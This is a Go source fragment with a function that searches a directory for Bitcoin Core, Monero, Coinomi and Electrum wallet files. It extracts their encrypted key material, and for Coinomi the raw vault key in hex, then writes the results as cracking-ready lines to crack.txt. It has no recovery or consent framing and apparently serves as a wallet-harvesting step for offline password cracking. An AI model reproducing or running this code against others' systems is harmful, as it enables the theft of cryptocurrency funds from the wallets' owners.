package main

import (
	"encoding/hex"
	"os"
	"path/filepath"
	"regexp"
	"strings"
)

var reCoin = regexp.MustCompile(`([A-Za-z0-9:_\-]{3,80})\{"encryptedData":"([A-Za-z0-9+/=]{8,800})","iv":"([A-Za-z0-9+/=]{8,60})"\}`)

func grab(s, re string) string {
	m := regexp.MustCompile(re).FindStringSubmatch(s)
	if m == nil {
		return ""
	}
	return m[1]
}

func classifyWallets(base string) {
	var b strings.Builder
	filepath.Walk(base, func(p string, i os.FileInfo, err error) error {
		if err != nil || i == nil || i.IsDir() || i.Size() == 0 || i.Size() > 12<<20 {
			return nil
		}
		low := strings.ToLower(filepath.Base(p))
		switch {
		case low == "wallet.dat":
			b.WriteString(p + "\tbitcoin-core\tbitcoin2john\n")
			return nil
		case strings.HasSuffix(low, ".keys"):
			b.WriteString(p + "\tmonero\tkeys-file\n")
			moneroSeed(p, base)
			return nil
		case low == ".vault-key":
			if d, e := os.ReadFile(p); e == nil {
				b.WriteString(p + "\tcoinomi-key\t" + hex.EncodeToString(d) + "\n")
			}
			return nil
		case low == "coinomi.sqlite":
			d, e := os.ReadFile(p)
			if e != nil {
				return nil
			}
			for _, m := range reCoin.FindAllStringSubmatch(string(d), 300) {
				b.WriteString(p + "\tcoinomi\t" + m[1] + "\tiv=" + m[3] + "\tdata=" + m[2] + "\n")
			}
			return nil
		}
		if !strings.HasSuffix(low, ".json") && low != "default_wallet" {
			return nil
		}
		d, e := os.ReadFile(p)
		if e != nil {
			return nil
		}
		s := string(d)
		if !strings.Contains(s, "keystore.encrypt") {
			return nil
		}
		salt := grab(s, `"salt":\s*"([0-9a-fA-F]+)"`)
		iv := grab(s, `"iv":\s*"([0-9a-fA-F]+)"`)
		ct := grab(s, `"keystore\.encrypt":\s*"([0-9a-fA-F]+)"`)
		if ct != "" {
			b.WriteString(p + "\telectrum\t$electrum$" + salt + "$" + iv + "$" + ct + "\n")
		}
		return nil
	})
	if b.Len() > 0 {
		os.WriteFile(filepath.Join(base, "crack.txt"), []byte(b.String()), 0o644)
	}
	logf("wclass lines=%d", strings.Count(b.String(), "\n"))
}
